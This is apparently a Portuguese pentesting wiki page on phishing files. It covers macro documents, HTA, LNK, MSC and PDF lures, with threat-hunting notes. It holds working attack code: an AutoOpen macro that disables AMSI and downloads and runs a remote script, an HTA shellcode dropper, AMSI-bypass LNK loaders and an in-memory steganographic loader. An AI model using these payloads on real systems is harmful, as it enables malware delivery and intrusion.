# <span class="translation-source-anchor" id="phishing-files--documents"></span>Arquivos e documentos de phishing

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Documentos do Office

O Microsoft Word valida os dados do arquivo antes de abri-lo. A validação dos dados é realizada por meio da identificação da estrutura de dados, de acordo com o padrão OfficeOpenXML. Se ocorrer algum erro durante a identificação da estrutura de dados, o arquivo analisado não será aberto.

Normalmente, arquivos do Word que contêm macros usam a extensão `.docm`. No entanto, é possível renomear o arquivo alterando sua extensão e ainda manter a capacidade de executar macros.\
Por exemplo, um arquivo RTF não oferece suporte a macros por definição, mas um arquivo DOCM renomeado para RTF será processado pelo Microsoft Word e poderá executar macros.\
Os mesmos mecanismos internos se aplicam a todos os programas do pacote Microsoft Office (Excel, PowerPoint etc.).

Você pode usar o seguinte comando para verificar quais extensões serão executadas por alguns programas do Office:

```bash
assoc | findstr /i "word excel powerp"
```

Arquivos DOCX que fazem referência a um modelo remoto (Arquivo –Opções –Suplementos –Gerenciar: Modelos –Ir) que inclui macros também podem “executar” macros.

### <span class="translation-source-anchor" id="external-image-load"></span>Carregamento de imagem externa

Acesse: _Inserir --> Partes Rápidas --> Campo_\
_**Categorias**: Links e Referências, **Nomes de campo**: includePicture, e **Nome do arquivo ou URL**:_ http://<ip>/whatever

![Documentos do Office - Carregamento de imagem externa: Acesse: Inserir -- Partes Rápidas -- Campo](<../../images/image (155).png>)

Para analisar um documento recebido, em vez de criar um, consulte [Análise de macros VBA: código inútil e UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Backdoor por macros

É possível usar macros para executar código arbitrário a partir do documento.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Funções de carregamento automático

Quanto mais comuns forem, maior será a probabilidade de o antivírus detectá-las.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Exemplos de código de macros

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` com fragmentos de payload nas células

Uma macro `.xlsm` pode manter um executável codificado em células da planilha, em vez de no código-fonte VBA. No exemplo relatado, `Workbook_Open` chama uma rotina que concatena o Base64 de `Sheets("Sheet 1").Range("D11")` para baixo até encontrar uma célula vazia, decodifica-o, grava-o em `%ProgramData%` e o inicia. A macro precisa estar habilitada ou autorizada a ser executada automaticamente; o trecho mostra apenas a reconstrução a partir das células, não as rotinas auxiliares de decodificação e gravação do arquivo.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

A rotina relatada grava e inicia o arquivo somente quando `Dir(payload) = ""`. Se esse caminho já existir, ela ignora ambas as ações nas aberturas subsequentes.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Remover metadados manualmente

Acesse **Arquivo > Informações > Inspecionar Documento > Inspecionar Documento**, o que abrirá o Inspetor de Documentos. Clique em **Inspecionar** e, em seguida, em **Remover Tudo** , ao lado de **Propriedades do Documento e Informações Pessoais**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Extensão .doc

Quando terminar, selecione a lista suspensa **Salvar como tipo** e altere o formato de **`.docx`** para **Word 97-2003 `.doc`**.\
Faça isso porque você **não pode salvar macros dentro de um `.docx`** e há um **estigma** **em torno da** extensão habilitada para macros **`.docm`** (por exemplo, o ícone da miniatura tem um enorme `!` e alguns gateways de web/e-mail os bloqueiam completamente). Portanto, esta **extensão legada `.doc` é o melhor compromisso**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Geradores de macros maliciosas

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Gerador de Macros Mythic**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>Macros de execução automática do LibreOffice ODT (Basic)

Os documentos do LibreOffice Writer podem incorporar macros Basic e executá-las automaticamente quando o arquivo é aberto, vinculando a macro ao evento **Abrir documento** (Ferramentas → Personalizar → Eventos → Abrir documento → Macro…).<sup>[[1]](#references)</sup> Uma macro simples de shell reverso tem esta aparência:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Observe as aspas duplicadas (`""`) dentro da string – o LibreOffice Basic as usa para escapar aspas literais, então cargas úteis que terminam com `...==""")` mantêm equilibrados tanto o comando interno quanto o argumento de Shell.

Dicas de entrega:

- Salve como `.odt` e vincule a macro ao evento do documento para que ela seja executada imediatamente quando ele for aberto.
- Ao enviar e-mails com `swaks`, use `--attach @resume.odt` (o `@` é necessário para que os bytes do arquivo, e não a string do nome do arquivo, sejam enviados como anexo). Isso é fundamental ao abusar de servidores SMTP que aceitam destinatários arbitrários de `RCPT TO` sem validação.

## <span class="translation-source-anchor" id="hta-files"></span>Arquivos HTA

Um HTA é um programa do Windows que **combina HTML e linguagens de script (como VBScript e JScript)**. Ele gera a interface do usuário e é executado como um aplicativo "totalmente confiável", sem as restrições do modelo de segurança de um navegador.

Um HTA é executado usando **`mshta.exe`**, que normalmente é **instalado** junto com o **Internet Explorer**, tornando **`mshta` dependente do IE**. Portanto, se ele tiver sido desinstalado, os HTAs não poderão ser executados.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Cartões de anexos falsos em e-mails HTML

Um e-mail HTML pode imitar o cartão nativo de pré-visualização de anexos de um provedor, em vez de conter um anexo real. A Talos observou um cartão do Gmail recriado a partir de quatro partes MIME PNG embutidas e codificadas em Base64. Todo o controle visual estava envolvido em uma única âncora, e um valor de destinatário em `?m=<target-id>` permitia o rastreamento por destinatário. O link começava com `//`, em vez de `http://` ou `https://`; os navegadores resolvem essa forma relativa ao protocolo, mas os extratores de URL que correspondem apenas a URLs totalmente qualificadas podem não detectá-la.<sup>[[11]](#references)</sup>

Durante a análise, inspecione o MIME bruto em vez de confiar na lista de anexos renderizada. Reconstrua como as partes de imagem embutidas formam o cartão visual, identifique a âncora que o envolve e normalize os valores `href` relativos ao protocolo antes de extrair URLs.<sup>[[11]](#references)</sup>

Para testes de falsificação do remetente do envelope/cabeçalho e de alinhamento do DMARC, consulte [Contramedidas contra falsificação de e-mails SMTP](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Forçar a autenticação NTLM

Há várias maneiras de **forçar a autenticação NTLM "remotamente"**; por exemplo, você poderia adicionar **imagens invisíveis** a e-mails ou a páginas HTML que o usuário acessará (até mesmo um MitM HTTP?). Ou enviar à vítima o **endereço de arquivos** que irão **acionar** uma **autenticação** simplesmente ao **abrir a pasta.**

**Confira estas ideias e outras mais nas páginas a seguir:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Relay NTLM

Não se esqueça de que você não pode apenas roubar o hash ou a autenticação, mas também **realizar ataques de relay NTLM**:

- [**Ataques de relay NTLM**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (relay NTLM para certificados)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>Atalho para `ftp.exe` para preparar comandos locais

Um atalho pode iniciar `ftp.exe -s:icon.ico` com um arquivo de comandos de texto disfarçado por uma extensão de imagem.<sup>[[12]](#references)</sup> A opção `-s:` lê comandos FTP locais; no Windows 8 e versões posteriores, esse arquivo precisa estar codificado em UTF-8.<sup>[[13]](#references)</sup> Uma linha que começa com `!` executa um comando local por meio de `cmd /c`, sem enviar esse comando a um servidor FTP. Não é necessária uma conexão FTP para esse método de execução local.<sup>[[14]](#references)</sup> Na cadeia relatada, o script FTP acessava um segundo arquivo de comandos. A linha completa com `!` é importante: apenas `!more res.ico` exibe o arquivo, enquanto um pipe para `cmd` executa seu conteúdo.<sup>[[12]](#references)[[14]](#references)</sup>

A mesma cadeia usava uma tarefa recorrente para reler um arquivo de comandos gravável, em vez de instalar um novo executável a cada atualização. A ação da tarefa era `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`; o arquivo continha um comando que buscava instruções quando executado. Uma variante relacionada baixava um arquivo de comandos substituto antes da execução agendada. O arquivo precisa estar presente e legível quando a tarefa for acionada; `conhost` não eleva a tarefa além do token do usuário configurado.<sup>[[12]](#references)</sup> Consulte [execução de tarefas agendadas](../../windows-hardening/lateral-movement/atexec.md) para saber como as tarefas funcionam.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Atalho em VHDX com MSI oculto e documento chamariz

Um VHDX montado pode exibir um LNK visível enquanto mantém um MSI e uma planilha chamariz ocultos no mesmo volume. Na cadeia relatada, o LNK usava `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. O separador `&` abre o chamariz mesmo se o comando do instalador falhar; a abertura do documento não comprova que a instalação foi bem-sucedida. Esta é uma variação de entrega da [execução de ações personalizadas de MSI](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), não uma elevação de privilégios por MSI por si só.<sup>[[12]](#references)</sup>

Para este MSI, `CustomAction.Type` **194** combina um EXE armazenado na tabela `Binary` (**2**) com as sinalizações de ignorar código de retorno (**64**) e assíncrona (**128**). A combinação **64 + 128** significa que o Windows Installer não espera o EXE terminar; a sinalização 128 isoladamente esperaria até o fim da sequência.<sup>[[15]](#references)[[16]](#references)</sup> Confira o `Source` da ação em relação à tabela `Binary` e sua posição em `InstallExecuteSequence` antes de atribuir a execução a esse EXE incorporado.<sup>[[12]](#references)[[15]](#references)</sup> Um [caminho UNC WebDAV pode entregar um MSI remoto](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), mas esse é um ponto de entrada diferente.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>Carregadores LNK + cargas incorporadas em ZIP (cadeia sem arquivos)

Campanhas altamente eficazes entregam um ZIP que contém dois documentos-isca legítimos (PDF/DOCX) e um arquivo .lnk malicioso. O truque é que o carregador PowerShell real fica armazenado nos bytes brutos do ZIP, após um marcador exclusivo, e o .lnk o extrai e executa totalmente na memória.<sup>[[2]](#references)</sup>

Fluxo típico implementado pelo comando de uma linha do PowerShell no .lnk:

1) Localiza o ZIP original em caminhos comuns: Desktop, Downloads, Documents, %TEMP%, %ProgramData% e na pasta pai do diretório de trabalho atual.
2) Lê os bytes do ZIP e procura um marcador codificado (por exemplo, xFIQCV). Tudo o que vem após o marcador é a carga PowerShell incorporada.
3) Copia o ZIP para %ProgramData%, extrai seu conteúdo nesse local e abre o documento-isca .docx para parecer legítimo.
4) Ignorar o AMSI no processo atual: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Desofusca a próxima etapa (por exemplo, removendo todos os caracteres #) e a executa na memória.

Esqueleto de exemplo em PowerShell para extrair e executar a etapa incorporada:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Observações
- A distribuição costuma abusar de subdomínios de PaaS confiáveis (por exemplo, *.herokuapp.com) e pode condicionar a entrega das cargas (servindo ZIPs inofensivos com base no IP/UA).
- A etapa seguinte frequentemente descriptografa shellcode em base64/XOR e o executa por meio de Reflection.Emit + VirtualAlloc para minimizar os artefatos em disco.

Persistência usada na mesma cadeia
- Sequestro de COM TypeLib do controle Microsoft Web Browser para que o IE/Explorer ou qualquer aplicativo que o incorpore reinicie a carga automaticamente.<sup>[[2]](#references)[[4]](#references)</sup> Veja os detalhes e comandos prontos para uso aqui:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- Arquivos ZIP que contêm a string de marcador ASCII (por exemplo, xFIQCV) anexada aos dados do arquivo.
- .lnk que enumera pastas pai/do usuário para localizar o ZIP e abre um documento-isca.
- Adulteração do AMSI via `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Conversas comerciais de longa duração que terminam com links hospedados em domínios de PaaS confiáveis.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Encenação com isca primeiro via LNK → persistência por tarefa agendada → carregamento lateral de CPL confiável

Outro padrão recorrente é um **`.lnk` que se faz passar por documento** e abre imediatamente uma isca inofensiva enquanto prepara a cadeia real em segundo plano.<sup>[[3]](#references)</sup>

Fluxo de trabalho observado:
1. O atalho **se faz passar por um PDF** e usa `conhost.exe` ou um proxy semelhante para iniciar um baixador PowerShell ofuscado.
2. O PowerShell fragmenta tokens evidentes (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), fazendo com que detecções ingênuas que procuram `iwr`, `gci`, `ren`, `cpi` ou `schtasks` não identifiquem o comando.
3. O stager baixa **primeiro o documento-isca**, abre-o para a vítima e, em seguida, reconstrói os arquivos maliciosos em segundo plano.
4. As cargas podem ser gravadas com **extensões enganosas** e depois renomeadas removendo caracteres de preenchimento, adiando o aparecimento de artefatos óbvios `.exe` / `.cpl`.
5. A persistência é estabelecida com uma **tarefa agendada por minuto** que inicia um binário de host confiável a partir de um caminho gravável pelo usuário.

Indícios mínimos para a investigação desse padrão:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Uma estrutura de preparação útil a reconhecer é:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` ou `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Por que o segundo estágio é furtivo

No estudo de caso da Rapid7, a tarefa agendada iniciava repetidamente **`Fondue.exe`** a partir de `C:\Users\Public\`. Como **`APPWIZ.cpl`** foi preparado ao lado dele e exportava **`RunFODW`**, o binário confiável da Microsoft carregava lateralmente o CPL do invasor em vez da cópia legítima do sistema.

Em seguida, o CPL:
- Lê um blob **AES-256-CBC** de `C:\Windows\Tasks\editor.dat`
- Descriptografa-o por meio de **CNG do Windows / `bcrypt.dll`**
- Aloca memória executável e copia o shellcode descriptografado
- Executa-o indiretamente, passando o ponteiro do shellcode como retorno de chamada de **`EnumUILanguagesW`**

Vale a pena investigar separadamente essa última etapa: muitas vezes, o malware evita um salto direto `((void(*)())buf)()` e, em vez disso, abusa de uma **WinAPI legítima que aceita uma função de retorno de chamada** para transferir a execução.

A carga descriptografada nesta campanha era um shellcode **Donut** , que então mapeou o PE final inteiramente na memória e corrigiu **AMSI/WLDP/ETW** no processo atual antes de transferir a execução. Para mais informações sobre carregamento lateral e pós-processamento residente na memória, consulte:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Pontos de partida práticos para a investigação:
- Um `.lnk` iniciando `powershell.exe` ou `conhost.exe`, seguido de um documento-isca visível.
- Downloads de curta duração para **`C:\Users\Public\`** , seguidos imediatamente por renomeações de extensões sem sentido.
- Tarefas agendadas com nomes genéricos, como `GoogleErrorReport`, executadas a partir de **diretórios graváveis pelo usuário**.
- Binários confiáveis carregando arquivos **`.cpl` / `.dll`** do mesmo diretório que não seja do sistema.
- Blobs de texto em Base64 gravados em **`C:\Windows\Tasks\`** e depois lidos pelo módulo carregado lateralmente.

Para carregar applets remotamente de forma direta, em vez de fazer o carregamento lateral de CPLs locais, consulte [Applets do Painel de Controle via WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Cargas delimitadas por esteganografia em imagens (stager do PowerShell)

Cadeias recentes de carregadores entregam um JavaScript/VBS ofuscado que decodifica e executa um stager do PowerShell em Base64. Esse stager baixa uma imagem (geralmente GIF) que contém uma DLL .NET codificada em Base64, oculta como texto simples entre marcadores exclusivos de início e fim. O script procura esses delimitadores (exemplos encontrados em campo: «<<sudo_png>> … <<sudo_odt>>>»), extrai o texto entre eles, decodifica-o de Base64 para bytes, carrega o assembly na memória e invoca um método de entrada conhecido com a URL do C2.<sup>[[5]](#references)</sup>

Fluxo de trabalho
- Estágio 1: dropper JS/VBS arquivado → decodifica Base64 incorporado → inicia um stager do PowerShell com -nop -w hidden -ep bypass.
- Estágio 2: stager do PowerShell → baixa uma imagem, extrai o Base64 delimitado por marcadores, carrega a DLL .NET na memória e chama seu método (por exemplo, VAI), passando a URL do C2 e as opções.
- Estágio 3: o loader recupera o payload final e normalmente o injeta por meio de process hollowing em um binário confiável (geralmente MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Saiba mais sobre process hollowing e execução por proxy usando utilitários confiáveis aqui:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Exemplo de PowerShell para extrair uma DLL de uma imagem e invocar um método .NET na memória:

<details>
<summary>Extrator e loader de payload esteganográfico do PowerShell</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Observações
- Isso corresponde à técnica ATT&CK T1027.003 (esteganografia/ocultação por marcadores).<sup>[[6]](#references)</sup> Os marcadores variam entre campanhas.
- O bypass de AMSI/ETW e a desofuscação de strings são comumente aplicados antes de carregar o assembly.
- Caça a ameaças: examine imagens baixadas em busca de delimitadores conhecidos; identifique o PowerShell acessando imagens e decodificando imediatamente blocos de Base64.

Veja também ferramentas de esteganografia e técnicas de extração:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>Droppers JS/VBS → preparação de PowerShell via Base64

Uma etapa inicial recorrente é um arquivo `.js` ou `.vbs` pequeno e fortemente ofuscado, distribuído dentro de um arquivo compactado. Seu único propósito é decodificar uma string Base64 incorporada e iniciar o PowerShell com `-nop -w hidden -ep bypass` para preparar a próxima etapa via HTTPS.<sup>[[5]](#references)</sup>

Lógica básica (abstrata):
- Ler o conteúdo do próprio arquivo
- Localizar um bloco Base64 entre strings de lixo
- Decodificar para obter código PowerShell em ASCII
- Executar com `wscript.exe`/`cscript.exe` invocando `powershell.exe`

Indícios para caça a ameaças
- Anexos JS/VBS arquivados que iniciam `powershell.exe` com `-enc`/`FromBase64String` na linha de comando.
- `wscript.exe` iniciando `powershell.exe -nop -w hidden` a partir de caminhos temporários do usuário.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Documentos MSC como contêineres de execução (GrimResource)

Os arquivos do Console de Gerenciamento Microsoft (`.msc`) são definições de console XML normalmente abertas pelo `mmc.exe`. **GrimResource** explora uma referência `StringTable` a um recurso `apds.dll` que contém uma antiga primitiva XSS, fazendo com que o JavaScript seja executado dentro do `mmc.exe` quando um usuário abre o console preparado. As amostras observadas combinaram ofuscação baseada em `transformNode` com **DotNetToJScript** para instanciar um payload .NET sem o caminho usual das macros do Office.<sup>[[9]](#references)</sup>

Para a triagem estática, trate um arquivo MSC não confiável como texto e **não** clique duas vezes nele:<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Indicadores de alta confiança em tempo de execução incluem `mmc.exe` carregando o CLR ou componentes de script, criando conexões de rede ou iniciando `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` ou um executável inesperado. O formato é legítimo, portanto as detecções devem correlacionar **origem + conteúdo XML/script suspeito + comportamento de `mmc.exe`** , em vez de bloquear todos os arquivos MSC.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>Redirecionadores de PDF/QR e filtragem de payloads

Um PDF não precisa de uma exploração para ser útil. Campanhas recentes incluem um **código QR ou link comum** em um documento aparentemente inofensivo, direcionam a sessão do navegador para fora dos controles de e-mail e personalizam o destino com o endereço do destinatário. A Microsoft documentou PDFs de 2025 cujas URLs de QR eram exclusivas para cada destinatário e levavam à infraestrutura de roubo de credenciais RaccoonO365; uma cadeia paralela usava filtragem por IP/ambiente para fornecer um caminho JavaScript/MSI a visitantes selecionados, mas um PDF inofensivo a scanners ou clientes não permitidos.<sup>[[10]](#references)</sup>

Faça a triagem tanto das ações do PDF quanto dos códigos QR renderizados. Um QR pode ser desenhado como vetor, em vez de armazenado como uma imagem extraível; portanto, rasterize todas as páginas e também extraia as imagens incorporadas:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Inspecione os destinos decodificados e os redirecionamentos em um sistema de análise isolado, sem autenticar. Recursos úteis para a busca incluem PDFs contendo apenas QR com corpos de e-mail quase vazios, o e-mail do destinatário incorporado em um parâmetro de consulta, vários redirecionamentos por serviços de hospedagem respeitáveis e conteúdo diferente retornado conforme o IP, a geolocalização, os cookies, o referenciador ou o agente do usuário. Compare as solicitações usando perfis controlados, pois uma única consulta de sandbox pode receber apenas a isca.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Arquivos do Windows usados para roubar hashes NTLM

Consulte a página sobre **locais para roubar credenciais NTLM**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [HTB Job – Macro do LibreOffice → webshell do IIS → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – Campanha ZipLine: um ataque sofisticado de phishing contra empresas dos EUA](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la Mode: rastreando as táticas do Dropping Elephant em uma cadeia de carregadores com temática chinesa](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Sequestro da TypeLib – Nova técnica de persistência COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – O carregador PhantomVAI distribui diversos infostealers](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – Esteganografia (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – Hollowing de processos (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – Execução por proxy de utilitários confiáveis de desenvolvedor: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: Console de Gerenciamento da Microsoft para acesso inicial e evasão](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Blog de Segurança da Microsoft – Agentes de ameaça aproveitam a temporada de impostos para distribuir campanhas de phishing com tema fiscal](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – cadeia de entrega UAT-11587 e backdoor Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER expande seu arsenal com PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - comando ftp](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - Tipo de ação personalizada 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
